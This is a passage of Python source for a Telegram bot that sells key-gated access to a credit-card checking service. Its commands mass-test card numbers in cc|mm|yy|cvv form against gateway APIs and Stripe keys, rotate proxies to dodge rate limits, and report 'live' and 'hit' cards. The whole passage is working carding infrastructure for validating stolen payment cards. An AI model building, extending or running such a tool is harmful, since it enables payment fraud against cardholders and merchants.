                await bot.send_photo(uid, photo=image_file_id, caption=text or None,
                                     parse_mode=ParseMode.HTML)
            else:
                await bot.send_message(uid, text, parse_mode=ParseMode.HTML)
            success += 1
        except Exception: fail += 1
        await asyncio.sleep(BC_RATE_LIMIT)
    await m.reply(f"📢 <b>Broadcast complete</b>\n✅ Sent → <b>{success}</b>\n❌ Failed → <b>{fail}</b>")

# ═══════════════════════════════════════════════════════════════
# BOT + ROUTER
# ═══════════════════════════════════════════════════════════════
bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher()
router = Router()
dp.include_router(router)

@router.message(Command("start"))
async def cmd_start(m: Message):
    uid = m.from_user.id
    STATE["users"].setdefault(str(uid), {"access": is_admin(uid), "key": None, "username": ""})
    STATE["users"][str(uid)]["username"] = m.from_user.username or STATE["users"][str(uid)].get("username", "")
    save_state()
    img = STATE.get("welcome_image")
    if img:
        try:
            await m.answer_photo(photo=img, caption=welcome_text(), reply_markup=welcome_kb(uid)); return
        except Exception: pass
    await m.answer(welcome_text(), reply_markup=welcome_kb(uid))

@router.message(Command("cmd"))
@router.message(Command("help"))
async def cmd_help(m: Message):
    if not has_access(m.from_user.id):
        await m.reply("❌ No access. Use /redeem &lt;key&gt;."); return
    is_adm = is_admin(m.from_user.id)
    text = (
        f"📖 <b>Commands</b>  ·  v{VERSION}\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>🔍 Card Checking</b>\n"
        f"/sh — single card or reply to msg\n"
        f"/msh — mass check (reply or paste)\n"
        f"<b>🛡 AVS Checking</b>\n"
        f"/avs — single AVS\n"
        f"/mavs — mass AVS\n"
        f"<b>📡 Proxies</b>\n"
        f"/proxy — add your personal proxies\n"
        f"/chkpxy — validate your proxies\n"
        f"/rmpxy — remove your proxies\n"
        f"/myproxies — view your pool\n"
        f"<b>📊 Info</b>\n"
        f"/stats — your stats\n"
        f"/session — running sessions\n"
        f"/files — resend last session files\n"
        f"/top — top hits\n"
        f"<b>💬 Feedback</b>\n"
        f"/fb — submit feedback\n"
        f"<b>⚙ Session</b>\n"
        f"/stop — stop current session\n"
        f"<b>🔑 Access</b>\n"
        f"/redeem — redeem key\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🖋 Dev → Not found"
    )
    if is_adm:
        text += "\n🛡 <code>/Acmd</code> → admin commands"
    await m.reply(text)

@router.message(Command("redeem"))
async def cmd_redeem(m: Message):
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/redeem FUN-BOT-XXXXXXXX</code>"); return
    key = args[1].strip()
    kdata = STATE["keys"].get(key)
    if not kdata: await m.reply("❌ Invalid key."); return
    if kdata.get("used"): await m.reply("❌ Key already used."); return
    kdata["used"] = True; kdata["owner"] = m.from_user.id
    uid = str(m.from_user.id)
    STATE["users"].setdefault(uid, {"access": False, "key": None, "username": ""})
    STATE["users"][uid]["access"] = True; STATE["users"][uid]["key"] = key
    STATE["users"][uid]["username"] = m.from_user.username or STATE["users"][uid].get("username", "")
    save_state()
    await m.reply("✅ Key redeemed. You now have access. Use /cmd.")

@router.message(Command("proxy"))
async def cmd_proxy(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    lines = []
    if m.reply_to_message and m.reply_to_message.document:
        try:
            file = await bot.get_file(m.reply_to_message.document.file_id)
            content = await bot.download_file(file.file_path)
            lines = content.read().decode("utf-8", errors="ignore").splitlines()
        except Exception as e: await m.reply(f"Failed: {e}"); return
    elif len(m.text.split(maxsplit=1)) > 1:
        lines = m.text.split(maxsplit=1)[1].splitlines()
    else:
        await m.reply("📡 Send your personal proxies one per line, or reply to a .txt file."); return
    proxies = [p.strip() for p in lines if p.strip()]
    if not proxies: await m.reply("No proxies."); return
    pool = get_user_proxies(m.from_user.id)
    pool["raw"] = proxies; pool["alive"] = []; save_state()
    await m.reply(f"📥 Saved <b>{len(proxies)}</b> personal proxies. Running preflight...")
    asyncio.create_task(proxy_preflight_and_report(bot, m.chat.id, m.from_user.id, proxies))

async def proxy_preflight_and_report(bot: Bot, chat_id: int, uid: int, proxies: list[str]):
    try:
        if not await check_egress():
            await bot.send_message(chat_id, "⚠️ Preflight aborted — cannot reach validation."); return
        result = await check_proxies_batch(proxies)
        alive, dead, bad = result["alive"], result["dead"], result["bad_format"]
        get_user_proxies(uid)["alive"] = alive; save_state()
        body = proxy_report_text(len(alive), len(dead), dead == 0 and bad == 0)
        if bad:
            sample = "\n".join(f"<code>{p[:60]}</code>" for p in bad[:3])
            body += f"\n\n⚠️ Bad format ({len(bad)})\n{sample}"
        if len(dead) == len(proxies) and not alive and not bad:
            sample = "\n".join(f"<code>{p[:60]}</code>" for p in proxies[:3])
            body += f"\n\n🔍 Debug — sample tested:\n{sample}"
        await bot.send_message(chat_id=chat_id, text=body)
    except Exception:
        log.exception("preflight failed")
        await bot.send_message(chat_id, "❌ Preflight crashed — check Render logs.")

@router.message(Command("chkpxy"))
async def cmd_chkpxy(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    raw = get_user_raw_proxies(m.from_user.id)
    if not raw: await m.reply("No personal proxies. Add via /proxy."); return
    await m.reply("🛡️ Checking your proxies...")
    await proxy_preflight_and_report(bot, m.chat.id, m.from_user.id, raw)

@router.message(Command("rmpxy"))
async def cmd_rmpxy(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    pool = get_user_proxies(m.from_user.id)
    pool["raw"] = []; pool["alive"] = []; save_state()
    await m.reply("🗑 Your personal proxies removed.")

@router.message(Command("myproxies"))
async def cmd_myproxies(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    pool = get_user_proxies(m.from_user.id)
    raw = pool.get("raw", []); alive = pool.get("alive", [])
    if not raw: await m.reply("You have no personal proxies.\nAdd with /proxy"); return
    lines = ["📡 <b>Your Personal Proxies</b>", "━━━━━━━━━━━━━━━━━━━━━",
             f"📥 Raw → <b>{len(raw)}</b>", f"✅ Alive → <b>{len(alive)}</b>",
             f"❌ Dead → <b>{len(raw) - len(alive)}</b>"]
    if alive:
        lines.append(""); lines.append("<b>Alive (first 10):</b>")
        for p in alive[:10]:
            lines.append(f"• <code>{proxy_display(p)}</code>")
    await m.reply("\n".join(lines))

@router.message(Command("stop"))
async def cmd_stop(m: Message):
    sess = SESSIONS.get(m.from_user.id)
    if sess and sess.get("running"):
        sess["cancel"] = True; await m.reply("⏹ Stopping — files will be sent shortly..."); return
    avs = AVS_SESSIONS.get(m.from_user.id)
    if avs and avs.get("running"):
        avs["cancel"] = True; await m.reply("⏹ Stopping AVS..."); return
    await m.reply("Nothing running.")

# ═══════════════════════════════════════════════════════════════
# SMART CARD EXTRACTION HELPER
# ═══════════════════════════════════════════════════════════════
async def _extract_cards_from_message(m: Message) -> list[str]:
    """Extract cards from inline args, reply text, reply caption, or reply file.
    Priority: inline args first (if present and contains cards), else reply."""
    # Priority 1: inline args
    args = m.text.split(maxsplit=1) if m.text else []
    if len(args) > 1 and args[1].strip():
        cards = extract_cards_from_text(args[1].strip())
        if cards:
            return cards

    # Priority 2: reply-to message
    if m.reply_to_message:
        r = m.reply_to_message
        text_parts = []
        if r.text:
            text_parts.append(r.text)
        if r.caption:
            text_parts.append(r.caption)
        if r.document:
            try:
                file = await bot.get_file(r.document.file_id)
                content = await bot.download_file(file.file_path)
                text_parts.append(content.read().decode("utf-8", errors="ignore"))
            except Exception:
                pass
        if text_parts:
            return extract_cards_from_text("\n".join(text_parts))

    return []

@router.message(Command("sh"))
async def cmd_sh(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    cards = await _extract_cards_from_message(m)
    if not cards:
        await m.reply("💳 No cards found in message or reply.\nSend <code>/sh cc|mm|yy|cvv</code> or reply to a message."); return
    uid = m.from_user.id
    if SESSIONS.get(uid, {}).get("running"): await m.reply("Session running."); return
    SESSIONS[uid] = {"running": True, "cancel": False}
    asyncio.create_task(run_mass_check(bot, uid, m.chat.id, cards, m))

@router.message(Command("msh"))
async def cmd_msh(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    cards = await _extract_cards_from_message(m)
    if not cards:
        await m.reply("💳 No cards found.\nSend cards inline, reply to a .txt file, or reply to a message with cards."); return
    uid = m.from_user.id
    if SESSIONS.get(uid, {}).get("running"): await m.reply("Session running."); return
    SESSIONS[uid] = {"running": True, "cancel": False}
    asyncio.create_task(run_mass_check(bot, uid, m.chat.id, cards, m))

@router.message(Command("avs"))
async def cmd_avs(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    cards = await _extract_cards_from_message(m)
    if not cards:
        await m.reply("💳 No cards found.\nSend <code>/avs cc|mm|yy|cvv</code> or reply to a message."); return
    if not STATE.get("avs_apis"): await m.reply("No AVS APIs configured."); return
    uid = m.from_user.id
    if AVS_SESSIONS.get(uid, {}).get("running"): await m.reply("AVS session running."); return
    AVS_SESSIONS[uid] = {"running": True, "cancel": False}
    asyncio.create_task(run_avs_check(bot, uid, m.chat.id, cards, m))

@router.message(Command("mavs"))
async def cmd_mavs(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    cards = await _extract_cards_from_message(m)
    if not cards:
        await m.reply("💳 No cards found.\nSend cards inline, reply to .txt, or reply to a message."); return
    if not STATE.get("avs_apis"): await m.reply("No AVS APIs configured."); return
    uid = m.from_user.id
    if AVS_SESSIONS.get(uid, {}).get("running"): await m.reply("AVS session running."); return
    AVS_SESSIONS[uid] = {"running": True, "cancel": False}
    asyncio.create_task(run_avs_check(bot, uid, m.chat.id, cards, m))

@router.message(Command("fb"))
async def cmd_fb(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    await handle_feedback(bot, m)

@router.message(Command("bc"))
async def cmd_bc(m: Message):
    if not is_admin(m.from_user.id): return
    await run_broadcast(bot, m)

@router.message(Command("stats"))
async def cmd_stats(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    stats = STATE["user_stats"].get(str(m.from_user.id))
    avs_stats = STATE["avs_user_stats"].get(str(m.from_user.id))
    if not stats and not avs_stats: await m.reply("No sessions yet."); return
    lines = ["📊 <b>Your Stats</b>", "━━━━━━━━━━━━━━━━━━━━━"]
    if stats:
        total = stats.get("total_cards", 0); hits = stats.get("total_hits", 0)
        rate = f"{hits / total * 100:.2f}%" if total else "—"
        last = stats.get("last_at", 0)
        last_str = datetime.utcfromtimestamp(last).strftime("%Y-%m-%d %H:%M") if last else "—"
        lines += [f"🔍 Check Sessions → <b>{stats.get('sessions', 0)}</b>",
                  f"📊 Cards → <b>{total:,}</b>",
                  f"💎 Hits → <b>{hits}</b>",
                  f"✅ Live → <b>{stats.get('total_live', 0)}</b>",
                  f"⛨ 3D → <b>{stats.get('total_3d', 0)}</b>",
                  f"📈 Hit rate → <b>{rate}</b>",
                  f"🏆 Best → <b>{stats.get('best_session_hits', 0)}</b> hits",
                  f"🕐 Last → {last_str} UTC"]
    if avs_stats:
        lines += ["", "🛡 <b>AVS Stats</b>",
                  f"🔍 Sessions → <b>{avs_stats.get('sessions', 0)}</b>",
                  f"📊 Cards → <b>{avs_stats.get('total', 0):,}</b>",
                  f"💎 Hits → <b>{avs_stats.get('hits', 0)}</b>",
                  f"⚡ Partial → <b>{avs_stats.get('partial', 0)}</b>"]
    await m.reply("\n".join(lines))

# ═══════════════════════════════════════════════════════════════
# /session — running sessions view
# ═══════════════════════════════════════════════════════════════
@router.message(Command("session"))
async def cmd_session(m: Message):
    uid = m.from_user.id
    is_admin_flag = is_admin(uid)

    active_card = []
    active_avs = []

    for u, s in SESSIONS.items():
        if not s.get("running"): continue
        if not is_admin_flag and u != uid: continue
        active_card.append((u, s))

    for u, s in AVS_SESSIONS.items():
        if not s.get("running"): continue
        if not is_admin_flag and u != uid: continue
        active_avs.append((u, s))

    if not active_card and not active_avs:
        await m.reply("📭 No running sessions.")
        return

    lines = ["⚡ <b>Running Sessions</b>", "━━━━━━━━━━━━━━━━━━━━━"]
    if active_card:
        lines.append(f"<b>🔍 Card Check ({len(active_card)})</b>")
        for u, s in active_card:
            c = _count_final(s)
            total = len(s.get("cards", []))
            pct = int(c["resolved"] / total * 100) if total else 0
            elapsed = int(time.time() - s.get("start", time.time()))
            stop_tag = " ⏸" if s.get("cancel") else ""
            lines.append(f"  · user <code>{u}</code> · {c['resolved']}/{total} ({pct}%) · "
                         f"{human_duration(elapsed)}{stop_tag}")
    if active_avs:
        lines.append(f"<b>🛡 AVS Check ({len(active_avs)})</b>")
        for u, s in active_avs:
            c = avs_count_final(s)
            total = len(s.get("cards", []))
            pct = int(c["resolved"] / total * 100) if total else 0
            elapsed = int(time.time() - s.get("start", time.time()))
            stop_tag = " ⏸" if s.get("cancel") else ""
            lines.append(f"  · user <code>{u}</code> · {c['resolved']}/{total} ({pct}%) · "
                         f"{human_duration(elapsed)}{stop_tag}")
    await m.reply("\n".join(lines))

# ═══════════════════════════════════════════════════════════════
# /files — resend last session files
# ═══════════════════════════════════════════════════════════════
@router.message(Command("files"))
async def cmd_files(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    last = LAST_SESSIONS.get(m.from_user.id)
    if not last: await m.reply("No previous session."); return
    sent = 0
    for name, content in last["files"].items():
        if not content.strip(): continue
        try:
            await m.answer_document(BufferedInputFile(content.encode("utf-8"), filename=name),
                                    caption=f"📄 <code>{name}</code>", parse_mode=ParseMode.HTML)
            sent += 1
        except Exception: pass
    await m.reply(f"📄 Resent {sent} files from session <code>{last['sid']}</code>.")

@router.message(Command("top"))
@router.message(Command("hits"))
async def cmd_top(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    last = LAST_SESSIONS.get(m.from_user.id)
    if not last: await m.reply("No previous session."); return
    hits = last.get("hits", [])
    if not hits: await m.reply("No hits in last session."); return
    lines = [f"🏆 <b>Top Hits ({len(hits)})</b>", "━━━━━━━━━━━━━━━━━━━━━"]
    for i, h in enumerate(hits[:20], 1):
        price = f"${h['price']} {h['currency']}" if h.get("price") != "?" else "N/A"
        lines.append(f"{i}. <code>{h['card']}</code>")
        lines.append(f"   {h['response']} · {price} · {h['gateway']}")
    if len(hits) > 20: lines.append(f"\n+{len(hits) - 20} more...")
    await m.reply("\n".join(lines))

# ═══════════════════════════════════════════════════════════════
# ADMIN — PANEL & COMMANDS
# ═══════════════════════════════════════════════════════════════
@router.message(Command("Acmd"))
async def cmd_acmd(m: Message):
    if not is_admin(m.from_user.id): return
    text = (
        "🛡 <b>ADMIN COMMANDS</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "<b>🔑 Keys & Users</b>\n"
        "/genkey [N] — generate N keys\n"
        "/users — list users\n"
        "<b>🌐 Card APIs</b>\n"
        "/addapi &lt;url&gt;\n"
        "/api\n"
        "/rmapi &lt;idx|url&gt;\n"
        "/apiprobe &lt;card&gt;\n"
        "<b>🛡 AVS APIs &amp; PKs</b>\n"
        "/addavsapi &lt;url&gt;\n"
        "/listavsapi\n"
        "/rmavsapi &lt;idx|url&gt;\n"
        "/addavspk &lt;pk&gt;\n"
        "/listavspk\n"
        "/rmavspk &lt;idx&gt;\n"
        "/addavssi &lt;si:secret&gt;\n"
        "/listavssi\n"
        "/rmavssi &lt;idx&gt;\n"
        "<b>📡 GCs &amp; Image</b>\n"
        "/setpublicgc &lt;chat_id&gt;\n"
        "/laudapromax &lt;chat_id&gt;\n"
        "/setimage (reply photo)\n"
        "/rmimage\n"
        "<b>📢 Broadcast</b>\n"
        "/bc &lt;text&gt; — to all users\n"
        "/bc (reply to image) — image broadcast\n"
        "/pendingfb — pending feedback\n"
        "<b>📊 Diagnostics</b>\n"
        "/overview\n"
        "/vps\n"
        "/apistats\n"
        "/pxystats\n"
        "/pxypurge\n"
        "/resetpxystats\n"
        "<b>💾 Backup</b>\n"
        "/backup\n"
        "/restore (reply to JSON)\n"
        "<b>⚙ Session</b>\n"
        "/panel — admin panel buttons\n"
        "/session — running sessions\n"
        "/stop — stop current session"
    )
    await m.reply(text)

@router.message(Command("panel"))
async def cmd_panel(m: Message):
    if not is_admin(m.from_user.id): return
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔑 Gen Key", callback_data="admin_genkey"),
         InlineKeyboardButton(text="📋 List Keys", callback_data="admin_listkeys")],
        [InlineKeyboardButton(text="🌐 Add API", callback_data="admin_addapi"),
         InlineKeyboardButton(text="📋 List APIs", callback_data="admin_listapis")],
        [InlineKeyboardButton(text="🛡 Add AVS API", callback_data="admin_addavsapi"),
         InlineKeyboardButton(text="📋 List AVS APIs", callback_data="admin_listavsapi")],
        [InlineKeyboardButton(text="🔐 Add PK", callback_data="admin_addavspk"),
         InlineKeyboardButton(text="📋 List PKs", callback_data="admin_listavspk")],
        [InlineKeyboardButton(text="🔧 Add SI", callback_data="admin_addavssi"),
         InlineKeyboardButton(text="📋 List SIs", callback_data="admin_listavssi")],
        [InlineKeyboardButton(text="🚀 Set Admin GC", callback_data="admin_setgc"),
         InlineKeyboardButton(text="🌐 Set Public GC", callback_data="admin_setpublicgc")],
        [InlineKeyboardButton(text="🖼 Set Image", callback_data="admin_setimage"),
         InlineKeyboardButton(text="👥 Users", callback_data="admin_users")],
        [InlineKeyboardButton(text="💾 Backup", callback_data="admin_backup")],
        [InlineKeyboardButton(text="✖ Close", callback_data="close")],
    ])
    await m.answer("⚙ <b>Admin Panel</b>", reply_markup=kb)

@router.message(Command("genkey"))
async def cmd_genkey(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1); count = 1
    if len(args) > 1 and args[1].isdigit(): count = min(int(args[1]), 50)
    keys = []
    for _ in range(count):
        k = gen_key()
        STATE["keys"][k] = {"used": False, "owner": None, "created": int(time.time())}
        keys.append(k)
    save_state()
    await m.reply(f"🔑 <b>Generated {count} key(s)</b>\n" +
                  "\n".join(f"<code>{k}</code>" for k in keys))

@router.message(Command("addapi"))
async def cmd_addapi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/addapi https://endpoint.url/</code>"); return
    url = args[1].strip()
    if url not in STATE["apis"]: STATE["apis"].append(url); save_state()
    await m.reply(f"✅ API added. Total: <b>{len(STATE['apis'])}</b>")

@router.message(Command("api"))
async def cmd_api(m: Message):
    if not is_admin(m.from_user.id): return
    if not STATE["apis"]: await m.reply("No APIs."); return
    await m.reply("🌐 <b>API Endpoints</b>\n" +
                  "\n".join(f"{i+1}. <code>{u}</code>" for i, u in enumerate(STATE["apis"])))

@router.message(Command("rmapi"))
async def cmd_rmapi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/rmapi &lt;index or url&gt;</code>"); return
    arg = args[1].strip()
    if arg.isdigit():
        idx = int(arg) - 1
        if 0 <= idx < len(STATE["apis"]):
            removed = STATE["apis"].pop(idx); save_state()
            await m.reply(f"🗑 Removed <code>{removed}</code>")
        else: await m.reply("Index out of range.")
    else:
        if arg in STATE["apis"]: STATE["apis"].remove(arg); save_state(); await m.reply(f"🗑 Removed <code>{arg}</code>")
        else: await m.reply("URL not found.")

@router.message(Command("addavsapi"))
async def cmd_addavsapi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/addavsapi https://avs-endpoint/</code>"); return
    url = args[1].strip()
    if url not in STATE["avs_apis"]: STATE["avs_apis"].append(url); save_state()
    await m.reply(f"✅ AVS API added. Total: <b>{len(STATE['avs_apis'])}</b>")

@router.message(Command("listavsapi"))
async def cmd_listavsapi(m: Message):
    if not is_admin(m.from_user.id): return
    if not STATE.get("avs_apis"): await m.reply("No AVS APIs."); return
    await m.reply("🛡 <b>AVS APIs</b>\n" +
                  "\n".join(f"{i+1}. <code>{u}</code>" for i, u in enumerate(STATE["avs_apis"])))

@router.message(Command("rmavsapi"))
async def cmd_rmavsapi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/rmavsapi &lt;index or url&gt;</code>"); return
    arg = args[1].strip()
    if arg.isdigit():
        idx = int(arg) - 1
        if 0 <= idx < len(STATE["avs_apis"]):
            removed = STATE["avs_apis"].pop(idx); save_state()
            await m.reply(f"🗑 Removed <code>{removed}</code>")
        else: await m.reply("Index out of range.")
    else:
        if arg in STATE["avs_apis"]: STATE["avs_apis"].remove(arg); save_state(); await m.reply(f"🗑 Removed <code>{arg}</code>")
        else: await m.reply("URL not found.")

@router.message(Command("addavspk"))
async def cmd_addavspk(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/addavspk pk_live_xxx</code>"); return
    pk = args[1].strip()
    if pk not in STATE["avs_pks"]: STATE["avs_pks"].append(pk); save_state()
    await m.reply(f"🔐 PK added. Total: <b>{len(STATE['avs_pks'])}</b>")

@router.message(Command("listavspk"))
async def cmd_listavspk(m: Message):
    if not is_admin(m.from_user.id): return
    pks = STATE.get("avs_pks", [])
    if not pks: await m.reply("No PKs."); return
    lines = [f"{i+1}. <code>{pk[:24]}...{pk[-6:]}</code>" for i, pk in enumerate(pks)]
    await m.reply("🔐 <b>Stripe PKs</b>\n" + "\n".join(lines))

@router.message(Command("rmavspk"))
async def cmd_rmavspk(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2 or not args[1].strip().isdigit():
        await m.reply("Usage: <code>/rmavspk &lt;index&gt;</code>"); return
    idx = int(args[1].strip()) - 1
    pks = STATE.get("avs_pks", [])
    if 0 <= idx < len(pks):
        removed = pks.pop(idx); save_state()
        await m.reply(f"🗑 Removed <code>{removed[:24]}...</code>")
    else: await m.reply("Index out of range.")

@router.message(Command("addavssi"))
async def cmd_addavssi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/addavssi si_xxx:secret_yyy</code>"); return
    si = args[1].strip()
    if ":" not in si: await m.reply("Format: <code>si_xxx:secret_yyy</code>"); return
    if si not in STATE["avs_setup_intents"]: STATE["avs_setup_intents"].append(si); save_state()
    await m.reply(f"🔧 SI added. Total: <b>{len(STATE['avs_setup_intents'])}</b>")

@router.message(Command("listavssi"))
async def cmd_listavssi(m: Message):
    if not is_admin(m.from_user.id): return
    sis = STATE.get("avs_setup_intents", [])
    if not sis: await m.reply("No setup intents."); return
    lines = [f"{i+1}. <code>{si.split(':')[0]}...</code>" for i, si in enumerate(sis)]
    await m.reply("🔧 <b>Setup Intents</b>\n" + "\n".join(lines))

@router.message(Command("rmavssi"))
async def cmd_rmavssi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2 or not args[1].strip().isdigit():
        await m.reply("Usage: <code>/rmavssi &lt;index&gt;</code>"); return
    idx = int(args[1].strip()) - 1
    sis = STATE.get("avs_setup_intents", [])
    if 0 <= idx < len(sis): sis.pop(idx); save_state(); await m.reply("🗑 Removed.")
    else: await m.reply("Index out of range.")

@router.message(Command("setpublicgc"))
async def cmd_setpublicgc(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/setpublicgc -100xxxxxxxxxx</code>"); return
    try: gc_id = int(args[1].strip())
    except ValueError: await m.reply("Invalid chat id."); return
    STATE["public_gc"] = gc_id; save_state()
    await m.reply(f"🌐 Public GC set: <code>{gc_id}</code>")

@router.message(Command("laudapromax"))
async def cmd_gc(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/laudapromax -100xxxxxxxxxx</code>"); return
    try: gc_id = int(args[1].strip())
    except ValueError: await m.reply("Invalid chat id."); return
    STATE["admin_gc"] = gc_id; save_state()
    await m.reply(f"🚀 Admin GC: <code>{gc_id}</code>")

@router.message(Command("setimage"))
async def cmd_setimage(m: Message):
    if not is_admin(m.from_user.id): return
    if not m.reply_to_message or not m.reply_to_message.photo:
        await m.reply("Reply to a photo with /setimage"); return
    STATE["welcome_image"] = m.reply_to_message.photo[-1].file_id; save_state()
    await m.reply("🖼 Image set.")

@router.message(Command("rmimage"))
async def cmd_rmimage(m: Message):
    if not is_admin(m.from_user.id): return
    STATE["welcome_image"] = None; save_state(); await m.reply("🗑 Image removed.")

@router.message(Command("users"))
async def cmd_users(m: Message):
    if not is_admin(m.from_user.id): return
    users = STATE.get("users", {})
    if not users: await m.reply("No users."); return
    lines = [f"👥 <b>Users ({len(users)})</b>", "━━━━━━━━━━━━━━━━━━━━━"]
    for uid, info in list(users.items())[:50]:
        access = "✅" if info.get("access") else "❌"
        uname = f"@{info.get('username','')}" if info.get("username") else ""
        lines.append(f"{access} <code>{uid}</code> {uname}")
    await m.reply("\n".join(lines))

@router.message(Command("apiprobe"))
async def cmd_apiprobe(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/apiprobe cc|mm|yy|cvv</code>"); return
    card = normalize_card(args[1].strip())
    if not card: await m.reply("Invalid format."); return
    if not STATE["apis"]: await m.reply("No API."); return
    admin_proxies = get_user_alive_proxies(ADMIN_ID)
    if not admin_proxies: await m.reply("No admin proxies."); return
    proxy = random.choice(admin_proxies)
    cc, mm, yy, cvv = card.split("|")
    url = f"{STATE['apis'][0].rstrip('/')}/?{cc}|{mm}|{yy}|{cvv}&proxy={proxy}"
    await m.reply(f"🔍 Probing...\n<code>{url}</code>")
    try:
        async with aiohttp.ClientSession() as http:
            async with http.get(url, timeout=aiohttp.ClientTimeout(total=API_TIMEOUT)) as r:
                await m.reply(f"Status: {r.status}\nRaw:\n<code>{(await r.text())[:1000]}</code>")
    except Exception as e: await m.reply(f"Error: <code>{e}</code>")

@router.message(Command("pxystats"))
async def cmd_pxystats(m: Message):
    if not is_admin(m.from_user.id): return
    stats = STATE.get("proxy_stats", {})
    if not stats: await m.reply("No proxy stats."); return
    lines = ["📊 <b>Proxy Quality (top 20)</b>", "━━━━━━━━━━━━━━━━━━━━━"]
    sorted_stats = sorted(stats.items(), key=lambda x: x[1].get("total", 0), reverse=True)[:20]
    for proxy, s in sorted_stats:
        total = s.get("total", 0)
        if total == 0: continue
        hits = s.get("hits", 0)
        unk = int(s["unknown"] / total * 100); err = int(s["error"] / total * 100)
        good = int(s["good"] / total * 100); consec = s.get("consec_error", 0)
        flag = "❌" if consec >= PROXY_CONSEC_ERROR_LIMIT else ("⚠️" if consec >= 3 else "✅")
        lines.append(f"{flag} <code>{proxy_display(proxy)}</code> — "
                     f"total={total} hits={hits} good={good}% unk={unk}% err={err}%")
    await m.reply("\n".join(lines))

@router.message(Command("apistats"))
async def cmd_apistats(m: Message):
    if not is_admin(m.from_user.id): return
    if not STATE["apis"]: await m.reply("No APIs."); return
    lines = ["🌐 <b>API Stats</b>", "━━━━━━━━━━━━━━━━━━━━━"]
    for ep in STATE["apis"]:
        st = API_STATS.get(ep, {}); calls = st.get("calls", 0); errors = st.get("errors", 0)
        rl = st.get("429", 0); cd = st.get("cooldown_until", 0)
        cd_str = f" (cd {int(cd - time.time())}s)" if cd > time.time() else ""
        err_pct = f"{errors / calls * 100:.1f}%" if calls else "—"
        lines.append(f"<code>{ep[:50]}</code>\n  calls={calls} errors={errors} ({err_pct}) 429={rl}{cd_str}")
    await m.reply("\n".join(lines))

@router.message(Command("resetpxystats"))
async def cmd_resetpxystats(m: Message):
    if not is_admin(m.from_user.id): return
    STATE["proxy_stats"] = {}; save_state(); await m.reply("Proxy stats cleared.")

@router.message(Command("pxypurge"))
async def cmd_pxypurge(m: Message):
    if not has_access(m.from_user.id): return
    removed = purge_dead_proxies(m.from_user.id)
    if not removed: await m.reply("No dead proxies in your pool."); return
    await m.reply(f"🧹 Purged {len(removed)}:\n" +
                  "\n".join(f"• {proxy_display(p)} — {r}" for p, r in removed[:20]))

@router.message(Command("pendingfb"))
async def cmd_pendingfb(m: Message):
    if not is_admin(m.from_user.id): return
    pending = STATE.get("feedback_pending", [])
    if not pending: await m.reply("No pending feedback."); return
    lines = [f"📩 <b>Pending Feedback ({len(pending)})</b>", "━━━━━━━━━━━━━━━━━━━━━"]
    for fb in pending[:20]:
        lines.append(f"#{fb['id']} — @{fb['username']} — {fb['text'][:50]}")
    await m.reply("\n".join(lines))

@router.message(Command("overview"))
async def cmd_overview(m: Message):
    if not is_admin(m.from_user.id): return
    users = STATE.get("users", {})
    access_users = sum(1 for u in users.values() if u.get("access"))
    active_card = sum(1 for s in SESSIONS.values() if s.get("running"))
    active_avs = sum(1 for s in AVS_SESSIONS.values() if s.get("running"))
    us = STATE.get("user_stats", {})
    total_cards = sum(s.get("total_cards", 0) for s in us.values())
    total_sessions = sum(s.get("sessions", 0) for s in us.values())
    total_hits = sum(s.get("total_hits", 0) for s in us.values())
    total_live = sum(s.get("total_live", 0) for s in us.values())
    total_3d = sum(s.get("total_3d", 0) for s in us.values())
    hit_rate = f"{total_hits / total_cards * 100:.2f}%" if total_cards else "—"
    avs_s = STATE.get("avs_user_stats", {})
    avs_total = sum(s.get("total", 0) for s in avs_s.values())
    avs_sessions = sum(s.get("sessions", 0) for s in avs_s.values())
    avs_hits = sum(s.get("hits", 0) for s in avs_s.values())
    avs_partial = sum(s.get("partial", 0) for s in avs_s.values())
    user_proxies = STATE.get("user_proxies", {})
    total_raw_p = sum(len(p.get("raw", [])) for p in user_proxies.values())
    total_alive_p = sum(len(p.get("alive", [])) for p in user_proxies.values())
